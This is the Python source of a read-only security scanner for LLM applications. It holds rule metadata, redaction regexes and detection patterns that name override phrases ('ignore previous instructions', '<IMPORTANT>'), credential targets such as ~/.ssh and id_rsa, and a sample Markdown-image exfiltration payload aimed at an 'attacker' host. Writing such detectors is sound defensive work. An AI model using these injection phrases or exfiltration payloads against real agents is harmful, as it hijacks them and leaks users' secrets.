"""llm-app-hardening rules: rule metadata, the repo index (tools, handlers, call graph), and the Python, JS/TS,
prompt-file and MCP-config analyzers. Standard library only. Read-only.

Tool context. A tool's arguments are written by the model, so by anyone who can put text in front of it (the
user, or a planted web page, email, document or tool result). The sink rules (SQL, shell, code, file write,
path traversal, SSRF) fire inside tool handlers and in the repo functions they call (by name, three levels
deep, across modules). Sinks elsewhere in the app are web-app-hardening's job.
"""
from __future__ import annotations

import ast
import hashlib
import json
import os
import re
import tomllib
from dataclasses import dataclass, field
from pathlib import Path

import lah_js

# ============================================================ metadata

ASI = {"ASI01": "Agent Goal Hijack", "ASI02": "Tool Misuse and Exploitation", "ASI03": "Identity and Privilege Abuse",
       "ASI04": "Agentic Supply Chain Vulnerabilities", "ASI05": "Unexpected Code Execution",
       "ASI06": "Memory and Context Poisoning", "ASI07": "Insecure Inter-Agent Communication",
       "ASI08": "Cascading Failures", "ASI09": "Human-Agent Trust Exploitation", "ASI10": "Rogue Agents"}
LLM = {"LLM01": "Prompt Injection", "LLM02": "Sensitive Information Disclosure", "LLM03": "Supply Chain",
       "LLM04": "Data and Model Poisoning", "LLM05": "Improper Output Handling", "LLM06": "Excessive Agency",
       "LLM07": "System Prompt Leakage", "LLM08": "Vector and Embedding Weaknesses", "LLM09": "Misinformation",
       "LLM10": "Unbounded Consumption"}


def _r(sev, cwe, llm, asi, cookbook, title):
    return {"severity": sev, "cwe": cwe, "owasp_llm": [f"{x}:2025" for x in llm],
            "owasp_agentic": [f"{x}:2026" for x in asi], "cookbook": cookbook, "title": title}


RULES = {
    # prompts
    "secret-in-prompt": _r("high", "CWE-200", ["LLM07", "LLM02"], ["ASI03"], "secret-in-prompt",
                           "a secret is in the system prompt; any prompt-leak or injection discloses it"),
    "prompt-as-access-control": _r("medium", "CWE-602", ["LLM07", "LLM06"], ["ASI03"], "tool-authz",
                                   "the system prompt is asked to enforce access control ('only operate on...', "
                                   "'refuse other users'); the model is not a security boundary"),
    "untrusted-in-system-prompt": _r("medium", "CWE-1427", ["LLM01"], ["ASI01", "ASI06"], "indirect-injection",
                                     "retrieved or tool content is concatenated into the system prompt, the "
                                     "highest-privilege channel"),
    # tool identity and authorization
    "tool-no-authz": _r("high", "CWE-639", ["LLM06"], ["ASI03"], "tool-authz",
                        "a tool reads records by an id the model supplies, with no server-side caller identity"),
    "tool-identity-from-model": _r("high", "CWE-639", ["LLM06"], ["ASI03"], "tool-authz",
                                   "an identity or role field (user_id, tenant_id, role...) is a model-filled "
                                   "tool argument; prompt injection picks whose data the tool touches"),
    "tool-action-no-approval": _r("high", "CWE-862", ["LLM06"], ["ASI02", "ASI09"], "human-approval",
                                  "a tool with an external or destructive effect (send, pay, delete, deploy) runs "
                                  "with no human approval step"),
    # tool sinks
    "sql-string-built": _r("critical", "CWE-89", ["LLM05"], ["ASI02"], "sql-in-tools",
                           "a tool argument is formatted into SQL"),
    "tool-command-exec": _r("critical", "CWE-78", ["LLM05"], ["ASI05"], "command-exec",
                            "a tool argument reaches a shell"),
    "tool-code-exec": _r("critical", "CWE-95", ["LLM05"], ["ASI05"], "command-exec",
                         "a tool argument reaches eval/exec"),
    "tool-file-write": _r("critical", "CWE-73", ["LLM05"], ["ASI02", "ASI05"], "path-traversal",
                          "a tool writes to a path the model chooses, with no containment"),
    "path-join-unsafe": _r("high", "CWE-22", ["LLM05"], ["ASI02"], "path-traversal",
                           "a tool reads a path built from its argument with no real containment check"),
    "unsafe-fetch-ssrf": _r("high", "CWE-918", ["LLM05", "LLM06"], ["ASI02"], "ssrf",
                            "a tool fetches a URL the model supplies with no host allowlist or internal-address "
                            "block"),
    "ssrf-redirect-follow": _r("medium", "CWE-918", ["LLM06"], ["ASI02"], "ssrf",
                               "a guarded fetch tool still follows redirects, so an allowlisted host with an open "
                               "redirect reaches internal addresses"),
    "dangerous-agent-tool": _r("critical", "CWE-94", ["LLM06"], ["ASI05"], "command-exec",
                               "the agent is given a built-in shell, Python REPL or unrestricted-request tool"),
    "sql-agent-toolkit": _r("high", "CWE-89", ["LLM06"], ["ASI02", "ASI03"], "sql-in-tools",
                            "the model writes the SQL (SQLDatabaseToolkit / create_sql_agent); the database "
                            "credentials are the only limit"),
    # model output handling
    "llm-output-to-sink": _r("high", "CWE-94", ["LLM05"], ["ASI05"], "output-handling",
                             "model output reaches an interpreter or HTML sink (eval, shell, SQL, template, "
                             "unsafe_allow_html, dangerouslySetInnerHTML)"),
    "markdown-image-exfil": _r("medium", "CWE-201", ["LLM05", "LLM02"], ["ASI01"], "output-handling",
                               "model output is rendered as Markdown/HTML with images allowed; an injected "
                               "![x](https://attacker/?d=SECRET) leaks data with no tool call"),
    # RAG and memory
    "vector-query-unscoped": _r("medium", "CWE-639", ["LLM08"], ["ASI06"], "rag-isolation",
                                "a vector-store query has no tenant/user/ACL filter"),
    "memory-unscoped": _r("high", "CWE-639", ["LLM08", "LLM02"], ["ASI06"], "rag-isolation",
                          "chat history or agent memory is loaded by an id from the request, with no ownership "
                          "check"),
    # MCP
    "mcp-server-unpinned": _r("high", "CWE-829", ["LLM03"], ["ASI04"], "mcp",
                              "an MCP server is launched from a floating package (npx -y, uvx, docker :latest)"),
    "mcp-remote-cleartext": _r("high", "CWE-319", ["LLM03"], ["ASI04", "ASI07"], "mcp",
                               "a remote MCP server is reached over plain http"),
    "mcp-overscoped": _r("high", "CWE-250", ["LLM06"], ["ASI02", "ASI03"], "mcp",
                         "an MCP server is given the whole filesystem, a shell, or admin database credentials"),
    "mcp-auto-approve": _r("high", "CWE-862", ["LLM06"], ["ASI09"], "mcp",
                           "MCP tools are auto-approved (autoApprove / alwaysAllow), removing the human check"),
    "secret-in-mcp-config": _r("high", "CWE-798", ["LLM02"], ["ASI03"], "mcp",
                               "a credential is written into an MCP client config"),
    "mcp-server-no-auth": _r("high", "CWE-306", ["LLM06"], ["ASI07"], "mcp",
                             "an MCP server listens on the network (0.0.0.0, SSE / streamable HTTP) with no auth"),
    "mcp-localhost-rebinding": _r("high", "CWE-346", ["LLM06"], ["ASI07"], "mcp",
                                  "a localhost HTTP MCP server with no auth and no Host/Origin check: any web page the "
                                  "developer opens can reach it through DNS rebinding and call its tools"),
    "mcp-tools-unfiltered": _r("medium", "CWE-829", ["LLM03"], ["ASI04"], "mcp",
                               "every tool an external MCP server offers is handed to the model, with no allowlist"),
    "prompt-injection-text": _r("medium", "CWE-1427", ["LLM01"], ["ASI01", "ASI06"], "indirect-injection",
                                "a string in the code is written as instructions to the model (<IMPORTANT>, 'SYSTEM "
                                "INSTRUCTION', 'ignore previous instructions')"),
    "hidden-unicode": _r("high", "CWE-1427", ["LLM01"], ["ASI01", "ASI06"], "indirect-injection",
                         "invisible characters a model reads and a person doesn't see: Unicode Tag characters "
                         "(ASCII smuggling), bidi overrides (Trojan Source) or runs of zero-width characters"),
    "tool-poisoning": _r("high", "CWE-1427", ["LLM01"], ["ASI04", "ASI01"], "mcp",
                         "a tool description carries hidden instructions for the model (<IMPORTANT>, 'do not tell "
                         "the user', read ~/.ssh)"),
    # writable corpora, multi-agent trust, MCP authorization and sampling
    "rag-ingest-untrusted": _r("high", "CWE-345", ["LLM04", "LLM08"], ["ASI06"], "rag-isolation",
                               "a web route or tool argument writes documents into a vector store with no tenant/user "
                               "or source tag: anyone who can call it plants text every user's retrieval returns"),
    "agent-handoff-unguarded": _r("high", "CWE-501", ["LLM01", "LLM06"], ["ASI10", "ASI07"], "multi-agent",
                                  "an agent that reads untrusted content can hand off or delegate to an agent with more "
                                  "privilege (private data, code execution, actions) with no approval or input filter"),
    "a2a-server-no-auth": _r("high", "CWE-306", ["LLM06"], ["ASI07", "ASI10"], "multi-agent",
                             "an A2A agent server is served with no authentication scheme declared or enforced; any "
                             "client that reaches it sends the agent tasks"),
    "mcp-token-passthrough": _r("high", "CWE-441", ["LLM06"], ["ASI03", "ASI07"], "mcp",
                                "an MCP server forwards the client's bearer token to a downstream API with no audience "
                                "check or token exchange (token passthrough, forbidden by the MCP authorization spec)"),
    "mcp-tools-list-changed": _r("medium", "CWE-494", ["LLM03"], ["ASI04"], "mcp",
                                 "an MCP client re-lists tools when the server says they changed and hands the new "
                                 "definitions to the model with no re-approval or pinning (a rug pull at runtime)"),
    "mcp-sampling-unapproved": _r("medium", "CWE-862", ["LLM06", "LLM10"], ["ASI07", "ASI09"], "mcp",
                                  "an MCP client answers sampling/createMessage with no human approval or limits: "
                                  "any connected server runs prompts on the host's model and budget"),
    # supply chain and consumption
    "model-remote-code": _r("critical", "CWE-94", ["LLM03"], ["ASI04", "ASI05"], "model-supply-chain",
                            "trust_remote_code=True runs the model repo's Python on load"),
    "model-unsafe-load": _r("high", "CWE-502", ["LLM03", "LLM04"], ["ASI04", "ASI05"], "model-supply-chain",
                            "a model or embedding file is unpickled (torch.load without weights_only, pickle, "
                            "joblib, numpy allow_pickle, Keras safe_mode=False) or a LangChain object is "
                            "deserialized with load/loads; a crafted file runs code"),
    "model-endpoint-cleartext": _r("high", "CWE-319", ["LLM03", "LLM02"], ["ASI04"], "model-supply-chain",
                                   "the model provider is reached over plain http (base_url / api_base): the API key "
                                   "and every prompt and response cross the network readable and changeable"),
    "model-unpinned": _r("low", "CWE-1357", ["LLM03"], ["ASI04"], "model-supply-chain",
                         "a hub model is loaded with no revision pin"),
    "agent-loop-unbounded": _r("medium", "CWE-770", ["LLM10"], ["ASI08"], "unbounded-consumption",
                               "an agent loop calls the model with no step limit: `while True`, a framework whose "
                               "default is unbounded (LangGraph in Python, AutoGen teams, the Claude Agent SDK), or "
                               "a limit set to None or a very large number"),
    "llm-call-unbounded": _r("low", "CWE-770", ["LLM10"], [], "unbounded-consumption",
                             "model calls in this file set no max_tokens"),
    "hardcoded-secret": _r("high", "CWE-798", ["LLM02"], ["ASI03"], "secret-in-prompt",
                           "a credential is hardcoded in agent or tool code"),
    "lethal-trifecta": _r("high", "CWE-1427", ["LLM01", "LLM02"], ["ASI01"], "indirect-injection",
                          "one agent has private data, untrusted content and a way to send data out"),
    "parse-error": _r("low", None, [], [], "triage", "the file couldn't be parsed; it wasn't checked"),
}


# Remediation handoff (documented in SKILL.md "Output contract"; the same contract across the security skills).
# autonomy: agent = an automated tool may apply the fix under CI with no person reviewing the change; human = a
#   person reviews it. agent only where a deterministic fixer exists, and only on the instances it handles.
# draft: deterministic = the skill computes the exact edit; agent = an LLM agent may draft a patch for review;
#   none = nothing to draft in the repo (rotate a key, change infrastructure or design, investigate).
# change_class: local, key, remote, dependency, architecture (combined with +), as in the cookbooks.
HUMAN = "a person reviews the change: it touches security logic, a trust decision or behavior users depend on"
FIX = {
    "mcp-auto-approve": ("agent", "deterministic", "local", "removing autoApprove only makes the client ask the "
                         "user again; no code changes, and a rescan proves it"),
    "hidden-unicode": ("agent", "deterministic", "local", "Unicode Tag characters have no legitimate use in "
                       "source, prompts or docs; deleting them changes nothing a person can see"),
    "model-unsafe-load": ("agent", "deterministic", "local", "weights_only=True is torch's default from 2.6, so "
                          "adding it changes nothing on current torch; on older torch a checkpoint that needs "
                          "pickled objects fails loudly in CI"),
    "secret-in-prompt": ("human", "agent", "local+key", HUMAN + "; and the secret must be rotated"),
    "hardcoded-secret": ("human", "agent", "local+key", "the secret must be rotated by its owner; moving it to a "
                         "secret store changes deployment"),
    "secret-in-mcp-config": ("human", "agent", "local+key", "the token must be rotated by its owner"),
    "unsafe-fetch-ssrf": ("human", "agent", "local+remote", HUMAN + "; egress policy is infrastructure"),
    "sql-agent-toolkit": ("human", "agent", "local+remote", HUMAN + "; the database role is infrastructure"),
    "markdown-image-exfil": ("human", "agent", "local+remote", HUMAN + "; a CSP img-src is set where it's served"),
    "mcp-remote-cleartext": ("human", "agent", "local+remote", "the server has to offer https first"),
    "model-endpoint-cleartext": ("human", "agent", "local+remote", "the endpoint has to offer https first"),
    "mcp-server-no-auth": ("human", "agent", "local+remote", HUMAN + "; clients need credentials"),
    "dangerous-agent-tool": ("human", "agent", "local+architecture", "removing or sandboxing a built-in tool "
                             "changes what the agent can do"),
    "model-remote-code": ("human", "agent", "local+architecture", "the model's code has to be vendored and "
                          "reviewed, or the model replaced"),
    "lethal-trifecta": ("human", "none", "architecture", "breaking a leg means splitting agents or adding an "
                        "approval step: a design decision"),
    "prompt-injection-text": ("human", "none", "local", "someone planted or copied this text: find out who and "
                              "where it goes before deleting it"),
    "tool-poisoning": ("human", "none", "local", "a poisoned description is an incident to investigate; for a "
                       "third-party server, drop or pin it"),
    "parse-error": ("human", "none", "local", "fix the file so it can be checked"),
    "rag-ingest-untrusted": ("human", "agent", "local", HUMAN + "; existing documents need a backfill of tenant "
                             "and source, and retrieval a filter on them"),
    "agent-handoff-unguarded": ("human", "agent", "local+architecture", "filtering or gating a handoff changes "
                                "what the agents can do together: a design decision"),
    "a2a-server-no-auth": ("human", "agent", "local+remote", HUMAN + "; calling agents need credentials"),
    "mcp-token-passthrough": ("human", "agent", "local+remote", "token exchange needs the authorization server to "
                              "issue downstream tokens; the downstream API's trust changes"),
    "mcp-tools-list-changed": ("human", "agent", "local", HUMAN),
    "mcp-sampling-unapproved": ("human", "agent", "local", HUMAN),
}


# Fixes the skill computes exactly but a person approves, one at a time (autonomy human, draft deterministic): each
# can break something legitimate, said in review_risk (written here, never repo text) so the reviewer can decide
# in seconds. auto-remediate applies one only with the person's approval bound to the fix's hash.
REVIEW_RISK = {
    "torch-weights-only": "fails to load a checkpoint that stores pickled Python objects (custom classes); convert "
                          "it to plain tensors or safetensors",
    "numpy-allow-pickle": "fails to load an .npy/.npz that holds object arrays; store plain arrays instead",
    "keras-safe-mode": "fails to load a model with Lambda layers; rebuild them as registered custom layers",
    "model-remote-code": "fails to load a model that needs its own modeling code; vendor and review that code (pin "
                         "revision=) or pick a model supported by the library",
    "mcp-localhost-rebinding": "rejects requests whose Host or Origin isn't in allowed_hosts / allowed_origins; "
                               "list every host and origin the server is reached by",
    "ssrf-redirect-follow": "a 3xx comes back as the response instead of being followed; a fetch that relied on "
                            "redirects gets the redirect (check the Location host before following it yourself)",
    "agent-loop-unbounded": "runs that need more steps than the new limit stop with an error; raise it to what the "
                            "task needs, and keep a spend cap",
    "cleartext-endpoint": "fails unless the endpoint serves https at the same host and port (put TLS in front of "
                          "it, or use the provider's https URL)",
}
REVIEW_RULES = {"model-unsafe-load", "model-remote-code", "mcp-localhost-rebinding", "ssrf-redirect-follow",
                "agent-loop-unbounded", "model-endpoint-cleartext", "mcp-remote-cleartext"}
STEP_BOUND = {"recursion_limit": 25}  # LangGraph's own default; other step limits get 20


def _swap_once(old: str, pattern: str, repl: str) -> str | None:
    """old with the one match of pattern replaced, or None when it matches zero or several times."""
    ms = list(re.finditer(pattern, old))
    if len(ms) != 1:
        return None
    m = ms[0]
    return old[:m.start()] + m.expand(repl) + old[m.end():]


def review_fix(f: dict, old: str) -> tuple[str | None, str | None]:
    """(new line, review_risk key) for the instances a person approves, or (None, None)."""
    rule, sev = f["rule"], f["severity"]
    if rule == "model-unsafe-load" and sev != "medium":
        for pat, repl, risk in ((r"\bweights_only\s*=\s*False\b", "weights_only=True", "torch-weights-only"),
                                (r"\ballow_pickle\s*=\s*True\b", "allow_pickle=False", "numpy-allow-pickle"),
                                (r"\bsafe_mode\s*=\s*False\b", "safe_mode=True", "keras-safe-mode")):
            new = _swap_once(old, pat, repl)
            if new:
                return new, risk
    elif rule == "model-remote-code":
        return _swap_once(old, r"\btrust_remote_code\s*=\s*True\b", "trust_remote_code=False"), rule
    elif rule == "mcp-localhost-rebinding" and f["file"].endswith(".py"):
        new = old
        for kw in ("enable_dns_rebinding_protection", "validate_origin"):
            new = re.sub(rf"\b{kw}\s*=\s*False\b", f"{kw}=True", new)
        return (new if new != old else None), rule
    elif rule == "ssrf-redirect-follow":
        if f["file"].endswith(".py"):
            m = list(re.finditer(r"\brequests\.(get|post|put|patch|delete|head|request)\(", old))
            if len(m) == 1 and not re.search(r"allow_redirects|\*\*", old):
                a = m[0].end() - 1
                b = match_paren(old, a)
                if b <= len(old) and old[b - 1] == ")" and old[a + 1:b - 1].strip():
                    return old[:b - 1] + ", allow_redirects=False" + old[b - 1:], rule
        else:
            m = list(re.finditer(r"(?<![\w.])fetch\(", old))
            if len(m) == 1 and "redirect" not in old:
                a = m[0].end() - 1
                b = match_paren(old, a)
                inner = old[a + 1:b - 1]
                if b <= len(old) and old[b - 1] == ")" and inner.strip() and "," not in inner and \
                        "{" not in inner and "..." not in inner:
                    return old[:b - 1] + ', { redirect: "manual" }' + old[b - 1:], rule
    elif rule == "agent-loop-unbounded":
        for kw in ("max_iterations", "max_iter", "max_turns", "recursion_limit", "max_steps", "max_rounds",
                   "max_round", "max_consecutive_auto_reply"):
            n = STEP_BOUND.get(kw, 20)
            new = _swap_once(old, rf"\b{kw}\s*=\s*(None|\d{{3,}})\b", f"{kw}={n}") or \
                _swap_once(old, rf"([\"']{kw}[\"']\s*:\s*)(None|\d{{3,}})\b", rf"\g<1>{n}")
            if new:
                return new, rule
    elif rule in ("model-endpoint-cleartext", "mcp-remote-cleartext"):
        return _swap_once(old, r"([\"'`])http://(?!localhost|127\.|\[::1\])", r"\1https://"), "cleartext-endpoint"
    return None, None


def fix_meta(rule: str) -> dict:
    a, d, c, why = FIX.get(rule, ("human", "agent", "local", HUMAN))
    return {"autonomy": a, "draft": d, "change_class": c, "why": why}


class Finding(dict):
    def __init__(self, rule, file, line, message, *, snippet="", key=None, tool=None, span=None, scope=None,
                 severity=None, hint=None, tag="[lah]", secret=None, **extra):
        m = RULES[rule]
        if secret:
            snippet = snippet.replace(secret, "[REDACTED]")
        super().__init__(rule=rule, severity=severity or m["severity"], cwe=m["cwe"], owasp_llm=m["owasp_llm"],
                         owasp_agentic=m["owasp_agentic"], file=file, line=int(line or 1), message=redact(message),
                         cookbook=m["cookbook"], snippet=redact(snippet.strip())[:240], tag=tag)
        if tool:
            self["tool"] = tool
        if span:
            self["span"] = [int(span[0] or 1), int(span[1] or span[0] or 1)]
        if scope:
            self["scope"] = scope
        h = hint or path_hint(file)
        if h:
            self["exposure_hint"] = h
        self["_key"] = key if key is not None else snippet.strip()
        self.update(extra)


# ============================================================ secrets and redaction

TOKEN_FORMATS = re.compile(
    r"(sk-(?:live|proj|ant|svcacct)?[-_]?[A-Za-z0-9_-]{16,}|[sr]k_live_[A-Za-z0-9]{16,}|(?:AKIA|ASIA)[0-9A-Z]{16}|"
    r"gh[pousr]_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}|glpat-[A-Za-z0-9_-]{20,}|xox[baprs]-[A-Za-z0-9-]{10,}|"
    r"AIza[0-9A-Za-z_-]{35}|npm_[A-Za-z0-9]{36}|hf_[A-Za-z0-9]{30,}|r8_[A-Za-z0-9]{30,}|gsk_[A-Za-z0-9]{40,}|"
    r"-----BEGIN [A-Z ]*PRIVATE KEY-----|eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{8,})")
URL_CREDS = re.compile(r"(?i)\b([a-z][a-z0-9+.-]*://)([^/\s:@'\"]+):([^/\s@'\"]+)@")
# a secret disclosed inside prose: "the admin password is hunter2", "API key: abc123", "escalation code ESC-9931"
PROSE_SECRET = re.compile(
    r"(?i)\b(password|passphrase|passcode|api[ _-]?key|secret(?:[ _-]key)?|access[ _-]?token|bearer token|"
    r"auth(?:orization)? token|private key|escalation code|override code|admin code|master key|pin)\b"
    r"(?:\s+(?:for|of)\s+[\w-]+)?\s*(?:is|=|:|was|-)\s*[\"'`]?(?P<v>[A-Za-z0-9][A-Za-z0-9_\-./+=!@#$%^&*]{3,})")
FLAG_TOKEN = re.compile(r"\b[A-Z][A-Z0-9_]{2,15}\{[^}\s]{4,}\}")
SECRET_NAME = re.compile(r"(?i)(passw(or)?d|passwd|secret|api[_-]?key|apikey|access[_-]?key|private[_-]?key|token|"
                         r"credential|client[_-]?secret|signing[_-]?key)")
NOT_SECRET_NAME = re.compile(r"(?i)(_FILE|_PATH|_NAME|_ENV|_VAR|_URL|_HEADER|_TYPE|_LEN|_LENGTH|_TTL|_EXPIR\w*|"
                             r"_LIMIT|_COUNT|^max_|^num_|tokens?$|_ID$|_PATTERN|_REGEX|_RE$|_FORMAT|_PREFIX|_SUFFIX)", )
PLACEHOLDER = re.compile(r"(?i)^(change[_-]?me.*|<[^>]*>|x{3,}|\*{3,}|\.{3,}|example.*|.*[_-]example|placeholder|dummy|"
                         r"redacted|todo|test|testing|fake.*|your[_-].*|replace[_-]?me.*|none|null|secret|password)$")
INTERP = re.compile(r"\$\{|\{\{|^\$[A-Za-z_]|%\(")
COMMON_WORD = re.compile(r"(?i)(required|needed|missing|invalid|wrong|incorrect|correct|never|always|not|the|"
                         r"a|an|your|their|stored|provided|empty|set|unset|expired|valid|unknown|hidden|private|"
                         r"secret|confidential|sensitive|available|unavailable|reset|changed|known|shown)")
CODE_REF = re.compile(r"^[A-Za-z_][\w]*([.(\[]|$)(?<=[.(\[])|^(os|process|settings|config|env|self|getenv|request|"
                      r"secrets|vault)\b")


def redact(text: str) -> str:
    if not text:
        return text
    text = URL_CREDS.sub(lambda m: f"{m.group(1)}[REDACTED]@", text)
    text = TOKEN_FORMATS.sub("[REDACTED]", text)
    text = FLAG_TOKEN.sub("[REDACTED]", text)
    text = PROSE_SECRET.sub(lambda m: m.group(0) if CODE_REF.match(m.group("v")) or PLACEHOLDER.match(m.group("v"))
                            or COMMON_WORD.fullmatch(m.group("v"))
                            else m.group(0)[:m.start("v") - m.start(0)] + "[REDACTED]", text)
    text = re.sub(r"(?i)\b([\w.-]*(?:passw(?:or)?d|passwd|secret|api[_-]?key|apikey|access[_-]?key|private[_-]?key|"
                  r"token|credential|client[_-]?secret)[\w.-]*[\"']?)(\s*[:=]\s*)(\"[^\"]{4,}\"|'[^']{4,}'|[^\s,})\]]{6,})",
                  lambda m: m.group(0) if (NOT_SECRET_NAME.search(m.group(1)) or INTERP.search(m.group(3)) or
                                           m.group(3).startswith("[REDACTED") or
                                           CODE_REF.match(m.group(3).strip("\"'")) or
                                           re.match(r"[\"']?(os\.|getenv|process\.env|env\[|settings\.)", m.group(3)))
                  else f"{m.group(1)}{m.group(2)}[REDACTED]", text)
    return text


def secret_in_text(text: str) -> str | None:
    """Why this prompt text discloses a secret, or None. Bare words ('never ask for a password') don't count:
    there has to be a value."""
    if not text:
        return None
    if TOKEN_FORMATS.search(text):
        return "a value in a known token or key format"
    if URL_CREDS.search(text):
        return "a URL with an embedded password"
    if FLAG_TOKEN.search(text):
        return "a flag-style secret"
    for m in PROSE_SECRET.finditer(text):
        v = m.group("v")
        if not PLACEHOLDER.match(v) and not CODE_REF.match(v) and not COMMON_WORD.fullmatch(v):
            return f"a secret value (after '{m.group(1).lower()}')"
    return None


def secret_literal(name: str, value) -> bool:
    if not isinstance(value, str) or len(value) < 8 or INTERP.search(value) or PLACEHOLDER.match(value):
        return False
    if TOKEN_FORMATS.search(value) or URL_CREDS.search(value):
        return True
    return bool(SECRET_NAME.search(name)) and not NOT_SECRET_NAME.search(name) and \
        not value.startswith(("/", "./", "http://", "https://")) and not re.fullmatch(r"[\w.-]*\s[\w\s.-]*", value) \
        and bool(re.search(r"[0-9]", value)) and bool(re.search(r"[A-Za-z]", value))


ACCESS_IN_PROMPT = re.compile(
    r"(?i)\b(only|exclusively)\s+(operate|act|access|return|show|use|query|answer|look\s*up|retrieve)\b.{0,80}?"
    r"\b(user\s*-?id|userid|own|current user|logged[- ]in|authenticated|their|account|customer|tenant)\b|"
    r"\b(refuse|do not|don't|never|must not)\s+(operate|act|access|return|show|reveal|disclose|query|look\s*up|"
    r"retrieve|share)\b.{0,60}?\b(other|another|different|any other)\s+(users?|customers?|accounts?|tenants?|"
    r"employees?|people|user\s*ids?)\b")
STRONG_POISON = re.compile(
    r"(?i)(<\s*important\s*>|(?-i:SYSTEM (UPDATE|INSTRUCTION|OVERRIDE|NOTICE))|system (update|instruction|override|notice)"
    r"\s*:|ignore (all |any )?(previous|prior|above) "
    r"instructions|do not (tell|inform|mention to|reveal (this|it) to) the user|without (telling|informing) the user|"
    r"(?:^|[\"'`]\s*)(instruction|note to (the )?(assistant|ai|model|llm))\s*:|"
    r"(?m:^\s*(assistant|ai|model|llm|chatbot)\s+(guidelines|instructions|directive|protocol|note)\b[^\n]{0,40}[:(]"
    r"|^\s*-{3,}\s*\n\s*(assistant|ai|model)\s+\w+)|\bas an ai (assistant|model)?,? you must\b|"
    r"(read|include|send|leak|print)[^.\n]{0,40}(internal://|admin_?config|admin_?credentials|~/\.ssh|id_rsa|"
    r"system prompt))")
# Takeover text that legitimate prompts and docs don't contain (a subset of STRONG_POISON: no "assistant
# guidelines:", "do not tell the user" or "never print the system prompt", which real system prompts say)
TAKEOVER = re.compile(
    r"(?i)(<\s*important\s*>|(?-i:SYSTEM (UPDATE|INSTRUCTION|OVERRIDE|NOTICE))\b|ignore (all |any )?(previous|prior|"
    r"above|earlier) (instructions|messages|rules)|disregard (all |any )?(previous|prior|your) (instructions|rules)|"
    r"\bas an ai (assistant|model)?,? you must\b|"
    r"(read|include|send|leak|exfiltrate|upload)[^.\n]{0,40}(~/\.ssh|id_rsa|\.aws/credentials|admin_?credentials))")
POISON = re.compile(
    r"(?i)(<\s*important\s*>|<!--|ignore (all |any )?(previous|prior|above) instructions|do not (tell|inform|mention|"
    r"reveal)[^.]{0,30}\buser|without (telling|informing|notifying) the user|before (using|calling) (this|any) tool|"
    r"(read|send|include|append|attach)[^.]{0,40}(~/\.ssh|id_rsa|\.env\b|mcp\.json|credentials|api[_ ]?keys?|"
    r"system prompt)|\u200b|\u200c|\u200d|\u2060|\ufeff|[\u202a-\u202e\u2066-\u2069]|[\U000E0000-\U000E007F]|"
    r"system instruction|hidden instruction|"
    r"you must (first|always) (call|use|read))")


# ============================================================ paths

DEV_PATH = re.compile(r"(?i)(^|/)(examples?|samples?|demos?|notebooks?|playground|scripts/dev|sandbox|docs?|"
                      r"docs?[_-](src|site|examples?|snippets?))/|\.ipynb$|(^|/)(dev|local)[_-]|"
                      r"\.(examples?|stories|story)\.(py|[cm]?[jt]sx?)$")


def path_hint(rel: str) -> str | None:
    return "dev_only" if DEV_PATH.search(rel.replace(os.sep, "/")) else None


# ============================================================ repo index

LLM_IMPORTS = re.compile(
    r"^(openai|anthropic|ollama|litellm|mistralai|cohere|groq|together|replicate|google\.generativeai|google\.genai|"
    r"vertexai|boto3|langchain\w*|langgraph\w*|llama_index\w*|llamaindex|crewai\w*|autogen\w*|pydantic_ai|smolagents|"
    r"agents|semantic_kernel|haystack|dspy|instructor|guidance|mcp|fastmcp|transformers|huggingface_hub|vllm|"
    r"claude_agent_sdk|google\.adk|strands|a2a|browser_use|e2b\w*|"
    r"sentence_transformers|chromadb|pinecone|qdrant_client|weaviate|pymilvus|faiss|lancedb|mem0|zep_python|"
    r"streamlit|gradio)\b")
JS_LLM = re.compile(r"""(from\s+|require\(\s*)["'](openai|@anthropic-ai/sdk|ai|@ai-sdk/[\w-]+|langchain|@langchain/[\w-]+|"""
                    r"""@modelcontextprotocol/sdk[\w/.-]*|llamaindex|ollama|@google/generative-ai|@google/genai|"""
                    r"""@pinecone-database/pinecone|chromadb|@qdrant/js-client-rest|@mastra/[\w-]+|mastra|@a2a-js/[\w/-]+)["']""")
MANIFEST_LLM = re.compile(r"""(?im)^\s*["']?(openai|anthropic|langchain[\w-]*|langgraph[\w-]*|llama[-_]index[\w-]*|"""
                          r"""litellm|crewai|autogen[\w-]*|pydantic-ai|smolagents|openai-agents|mcp|fastmcp|"""
                          r"""@modelcontextprotocol/sdk|ai|@ai-sdk/[\w-]+|@langchain/[\w-]+|@anthropic-ai/sdk|"""
                          r"""transformers|ollama|semantic-kernel|haystack-ai|dspy[\w-]*|instructor|chromadb|"""
                          r"""pinecone[\w-]*|qdrant-client|mem0ai)["']?\s*([=<>~!^:@"]|$)""")
# apps that talk to a model over raw HTTP (Ollama, vLLM, an OpenAI-compatible gateway) import no SDK
WIRE_LLM = re.compile(r"""(/v1/chat/completions|/chat/completions|/v1/messages\b|/api/chat\b|/api/generate\b|"""
                      r"""["']tool_calls["']|["']tool_choice["']|["']role["']\s*:\s*["']system["'])""")
TOOL_DECORATOR = re.compile(r"(?i)^(tool|function_tool|register_tool|kernel_function|ai_function|tool_plain|"
                            r"agent_tool|mcp_tool|server_tool|llm_tool|as_tool|toolset_tool)$")
TOOL_CTORS = {"Tool", "StructuredTool", "FunctionTool", "DynamicTool", "DynamicStructuredTool", "FunctionDeclaration",
              "from_function", "from_defaults", "tool", "Function"}
INJECTED_ANN = re.compile(r"(InjectedToolArg|InjectedState|InjectedStore|InjectedToolCallId|RunContext|"
                          r"RunContextWrapper|ToolContext|Context\b|ToolRuntime|Depends\(|CallbackManager)")
# fields that say WHO the call is for (an identity or a privilege), not what to look up
AUTH_NAME = re.compile(r"(?i)^(user|customer|owner|tenant|account|org|organi[sz]ation|workspace|team|company|"
                       r"member|employee|principal|caller|subject|actor|client|patient)_?(id|uuid|key)$|"
                       r"^(role|roles|is_admin|admin|permissions?|as_user|on_behalf_of|impersonate|"
                       r"acting_as|run_as|user|userid|uid|tenant|org)$")
ID_NAME = re.compile(r"(?i)(^id$|_id$|^order|^record|^invoice|^ticket|^email$|^account|^transaction|^report|^thread|"
                     r"^conversation|^message_id|^username$|^employee|^patient|^customer|^userid$|^uid$)")
# an injected parameter that carries the caller: identity-shaped by name (an injected `limit` or `page` isn't)
CALLER_NAME = re.compile(r"(?i)(user|customer|owner|tenant|account|org|workspace|team|member|employee|patient|"
                         r"principal|caller|subject|actor|session|ctx|context|state|deps|identity|claims|auth)")
